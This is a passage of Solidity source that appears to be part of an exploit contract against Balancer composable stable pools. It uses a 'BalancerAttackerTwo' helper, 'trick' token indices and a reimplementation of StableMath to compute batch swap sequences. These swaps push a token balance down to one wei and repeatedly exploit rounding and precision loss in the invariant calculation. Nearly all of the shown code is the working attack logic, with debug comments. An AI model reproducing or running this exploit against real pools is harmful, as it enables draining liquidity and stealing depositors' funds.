        uint256[] memory registeredBalances = copyUintArray(sC.balances); // TO avoid mutating the blaances. I could just scale them back down after but don't want to deal with potential rounding errors
        // for (uint i = 0; i < 3; i++) {
        //     console.log('Registered Balance:', registeredBalances[i]);
        // }
        // for (uint i; i <sC.balances.length; i++) {
        //     console.log('Pre-swap Balance:', sC.balances[i]);
        // }
        // console.log("Index In:", indexIn);
        // console.log("Index Out:", indexOut);
        // console.log("Amount Out:", amountOut);

        // _upscaleArray(registeredBalances, sC.sF);

        _upscaleArray(registeredBalances, sC.sF);
        // for (uint i; i <registeredBalances.length; i++) {
        //     console.log('Upscaled Pre-swap Balance:', registeredBalances[i]);
        // }
        
        uint256 amount = _upscale(amountOut, sC.sF[indexOut]);
        // console.log('Upscaled Amount Out:', amount);

        // uint256[] memory balances = new uint256[](2);
        // uint256 idx;
        // for (uint i = 0; i < 3; i++) {
        //     if (i!= sC.bptIndex) {
        //         balances[idx] = registeredBalances[i];
        //         idx++;
        //     }
        // }
        uint256[] memory balances = _dropBptItem(registeredBalances, sC.bptIndex);
        // for (uint i = 0; i < 2; i++) {
        //     console.log('amountsOut[]', i, ':', balances[i]);
        //     console.log('balances[]', i, ':', balances[i]);
        // }
        uint256 invariant = StableMath._calculateInvariant(
            sC.currentAmp,
            balances
        );
        // console.log('Invariant: ', invariant);
        
        // console.log('Index In:', indexIn);
        // console.log('Index Out:', indexOut);

        uint256[] memory amountsOut = new uint256[](balances.length);
        indexOut = _skipBptIndex(indexOut, sC.bptIndex);
        // amountsOut[_skipBptIndex(indexOut, sC.bptIndex)] = amount;
        amountsOut[indexOut] = amount;
        // for (uint256 i = 0; i < amountsOut.length; i++) {
        //     console.log('amountsOut[%d]: %s', i, amountsOut[i]);
        //     console.log('balances[%d]: %s', i, balances[i]);
        // }
        // console.log('Invariant:', invariant); 
        // console.log('Actual Supply: ', actualSupply);
        // console.log('actualSupply: ', actualSupply);

        uint256 bptamountIn = StableMath._calcBptInGivenExactTokensOut(
            sC.currentAmp,
            balances,
            amountsOut,
            actualSupply,
            invariant,
            sC.swapFeePercent
        );
        // console.log('Stable Math BPT amount in:', bptamountIn);

        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('Pre-swap Balance:', balances[i]);
        // }

        // balances[indexOut] = balances[indexOut].sub(amount);// could keep this and change balance here but I think logic is clearer how I currently have it
        balances[indexOut] = balances[indexOut] - amount;
        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('Post-swap Balance:', balances[i]);
        // }
        // uint256 postJoinExitSupply = actualSupply.sub(bptamountIn);
        uint256 postJoinExitSupply = actualSupply - bptamountIn;
        // console.log('postJoinExitSupply:', postJoinExitSupply);
        _updateInvariantAfterJoinExit(sC.currentAmp, balances, invariant, postJoinExitSupply, protocolFeePercentageCache);
        // console.log('TEST: ');
        // for (uint i = 0; i < 2; i++) {
        //     console.log('Pre-swap Balance:', balances[i]);
        // }
        // console.log('BPT amount in before downscale:', bptamountIn);
        // console.log('Pre Join Exit Invariant:', invariant);

        // //I gotta update/mutate the balances= which I think I can do honestly
        // //or I can do it afterwards (in generateamts1 through its own function which may make more sense
        // uint256 postJoinExitInvariant = StableMath._calculateInvariant(sC.currentAmp, balances);
        // console.log('Post Join Exict Invariant:', postJoinExitInvariant);

        // uint256 preJoinExitSupply = actualSupply;
        // uint256 postJoinExitSupply = actualSupply - bptamountIn;

        // uint256 supplyGrowthRatio = postJoinExitSupply.divDown(preJoinExitSupply);
        // uint256 feelessInvariant = invariant.mulDown(supplyGrowthRatio);

        // if (postJoinExitInvariant > feelessInvariant) { //if condition will pretty much always be true but keeping to maintain same logic
        //     uint256 invariantDeltaFromFees = postJoinExitInvariant - feelessInvariant;
        //     uint256 protocolOwnershipPercentage = Math.divDown(
        //         Math.mul(invariantDeltaFromFees, protocolFeePercentageCache),
        //         postJoinExitInvariant
        //     );
        //      if (protocolOwnershipPercentage > 0) {
        //         // console.log ('protocolOwnershipPercentage: %s', protocolOwnershipPercentage);
        //         uint256 protocolFeeAmount = ExternalFees.bptForPoolOwnershipPercentage(
        //             postJoinExitSupply,
        //             protocolOwnershipPercentage
        //         );
        //         actualSupply = postJoinExitSupply + protocolFeeAmount;
        //         console.log('Protocol Fee Amount:', protocolFeeAmount);
        //         console.log('New Actual Supply:', actualSupply);
        //      }

        // }


        return _downscaleUp(bptamountIn, sC.sF[sC.bptIndex]); // bpt wouldnt really ever be scaled/ have a scaling factor but this matches the logic anyway
        
    }

    //Balancer function modified to pass variable rather than read from storage
    function _skipBptIndex(uint256 index, uint256 bptIndex) internal view returns (uint256) {
        // Currently this is never called with an index passed in from user input, so this check
        // should not be necessary. Included for completion (and future proofing).
        _require(index != bptIndex, Errors.OUT_OF_BOUNDS);

        return index < bptIndex ? index : index.sub(1);
    }

    //Balancer function modified to pass variable rather than read from storage
    function _dropBptItem(uint256[] memory amounts, uint256 bptIndex) internal view returns (uint256[] memory) {
        uint256[] memory amountsWithoutBpt = new uint256[](amounts.length - 1);
        for (uint256 i = 0; i < amountsWithoutBpt.length; i++) {
            amountsWithoutBpt[i] = amounts[i < bptIndex ? i : i + 1];
        }

        return amountsWithoutBpt;
    }

    //We want the Round2 swaps to go in the direction from the lower sF -> higher sF
    function _determineSFSwapDirection(uint256[] memory sF) internal returns (uint256 indexIn, uint256 indexOut) {
        if (sF[0] < sF[1]) {
            indexIn = 0;
            indexOut = 1;
        } else {
            indexIn = 1;
            indexOut = 0;
        }
    }

    //This might be me overcomplicating things but with the change in sig figs as the balance gets lower i think there may have been a helper function
    function _truncateTo2SigDigits(uint256 value) internal pure returns (uint256) {
        // console.log('Truncating value:', value);
        if (value < 100) return value; // Already 2 digits or less

        uint256 digits = 0;
        uint256 temp = value;
        while (temp >= 100) { // counts to 2 sig figs (i.e. 99 or less)
            temp /= 10;
            digits++;
        }
        // digits is now the number of digits after the first two which we want to keep
        uint256 factor = 10 ** digits;
        return (value / factor) * factor;
    }

    function generateAmts2(SwapContext memory sC, BalancerAttackerTwo balancerHelper) internal returns (IVault.BatchSwapStep[] memory) {

        uint256[] memory swapAmounts = _calculateSwaps(sC, balancerHelper);

        uint256 actualLength;

        for (uint i =0; i< swapAmounts.length; i++) { // Again not really sure a way around this
            if (swapAmounts[i] != 0) {
                actualLength +=1;
            }
        }

        IVault.BatchSwapStep[] memory swapsRound2 = new IVault.BatchSwapStep[](actualLength);

        bool backwards;

        for (uint i =0; i < actualLength; i++) {

            if (backwards) {
                    swapsRound2[i] = IVault.BatchSwapStep({
                        poolId: sC.poolId,
                        assetInIndex: sC.trickIndex,
                        assetOutIndex: sC.nonTrickIndex,
                        amount: swapAmounts[i],
                        userData: ""
                    });
            } else {
                swapsRound2[i] = IVault.BatchSwapStep({
                    poolId: sC.poolId,
                    assetInIndex: sC.nonTrickIndex,
                    assetOutIndex: sC.trickIndex,
                    amount: swapAmounts[i],
                    userData: ""
                });
            }

            // This logic checks the previous swap to determine direction, which may not handle the very first swap properly.
            // I think this edge case is unlikely and maybe not even possible, as the tokens start with the same balance, so we shouldnt ever need to go 'backwards' for the first swap.
            if (swapAmounts[i] == 17) {
                backwards = true;
            } else {
                backwards = false;
            }
        }
        
        return swapsRound2;        
      
    }

    //Stack too deep so implemting this as a separate function
    function _calculateSwaps (
        SwapContext memory sC,
        BalancerAttackerTwo balancerHelper
        ) internal returns (uint256[] memory) {

        uint256[] memory newBalances = new uint256[](2);
        newBalances[0] = sC.balances[sC.nonTrickIndex];
        newBalances[1] = sC.balances[sC.trickIndex];
        uint256[] memory sF_new = new uint256[](2);
        uint256 idx = 0;
        for (uint i = 0; i< sC.sF.length; i++) {
            if (i!= sC.bptIndex) {
                sF_new[idx] = sC.sF[i];
                idx++;
            }
        }

        (uint256 indexIn, uint256 indexOut) = _determineSFSwapDirection(sF_new);

        uint256[] memory swapAmounts = new uint256[](150); // arbitrary length
        
        uint256 tracker;

        uint256 i = 0;

        while (tracker < sC.numSwaps) { // "numSwaps" is a little misleading here. It's not total swaps but sort of total "rounds" (each time balance goes to one and we swap "backwards" to continue swapping and incurring precision loss)
            uint256 amountOut;
            uint256 round;

            (newBalances, amountOut, round) = _calculateSwap(
                newBalances,
                sF_new,
                indexIn,
                indexOut,
                sC.trickAmt,
                sC.currentAmp,
                sC.swapFeePercent,
                balancerHelper,
                tracker
            );
            swapAmounts[i] = amountOut;
            tracker = round;
            i++;         
        }
        // for (uint j =0; j< newBalances.length; j++) {
        //     console.log('Final Balance after helper swaps:', j, ':', newBalances[j]);
        // }

        //this logic and the above newBalances creation may need to be adjusted to be more generic
        sC.balances[sC.nonTrickIndex] = newBalances[0];
        sC.balances[sC.trickIndex] = newBalances[1];
    
        return swapAmounts;

    }

    function _calculateSwap(
    uint256[] memory balances,
    uint256[] memory sF_new,
    uint256 indexIn,
    uint256 indexOut,
    uint256 trickAmt,
    uint256 currentAmp,
    uint256 swapFeePercent,
    BalancerAttackerTwo balancerHelper,
    uint256 track
    ) internal returns (uint256[] memory, uint256, uint256) {
        uint256 checkBal = balances[indexOut];
        uint256 amountOut;
        uint256 tokenInIndex;
        uint256 tokenOutIndex;

        if (checkBal > trickAmt) {
            if (checkBal > trickAmt + 1) {
                amountOut = checkBal - trickAmt - 1;
            } else {
                amountOut = trickAmt;
            }
            tokenInIndex = indexIn;
            tokenOutIndex = indexOut;
        } else {
            if (checkBal == 1) {
                tokenInIndex = indexOut;
                tokenOutIndex = indexIn;
                amountOut = _truncateTo2SigDigits(balances[indexIn]);
                track++;
            } else {
                console.log('-- I SCREWED UP --- (in _calculateSwap)');
                revert();
            }
        }
        // console.log('AmountOut: ', amountOut);

        try balancerHelper.swapGivenOut(
            balances,
            sF_new,
            tokenInIndex,
            tokenOutIndex,
            amountOut,
            currentAmp,
            swapFeePercent
        ) returns (uint256[] memory result) {
            return (result, amountOut, track);
        } catch {
            amountOut = amountOut * 90 / 100;
            try balancerHelper.swapGivenOut(
                balances,
                sF_new,
                tokenInIndex,
                tokenOutIndex,
                amountOut,
                currentAmp,
                swapFeePercent
            ) returns (uint256[] memory result) {
                return (result, amountOut, track);
            } catch {
                amountOut = amountOut * 90 / 100;
                try balancerHelper.swapGivenOut(
                    balances,
                    sF_new,
                    tokenInIndex,
                    tokenOutIndex,
                    amountOut,
                    currentAmp,
                    swapFeePercent
                ) returns (uint256[] memory result) {
                    return (result, amountOut, track);
                } catch {
                    // console.log('AmountOut final fail: ', amountOut);
                    // for (uint i =0; i< balances.length; i++) {
                    //     console.log('Balance final fail:', i, ':', balances[i]);
                    // }
                    // console.log('tokenInIndex final fail:', tokenInIndex);
                    // console.log('tokenOutIndex final fail:', tokenOutIndex);
                    // console.log('checkBal final fail:', checkBal);
                    // console.log('trickAmt final fail:', trickAmt);
                    // console.log('currentAmp final fail:', currentAmp);
                    // console.log('swapFeePercent final fail:', swapFeePercent);
                    console.log('-- I SCREWED UP ---(helper Loop)');
                    revert(); // This shouldn't usually trigger
                }
            }
        }
    }


    
}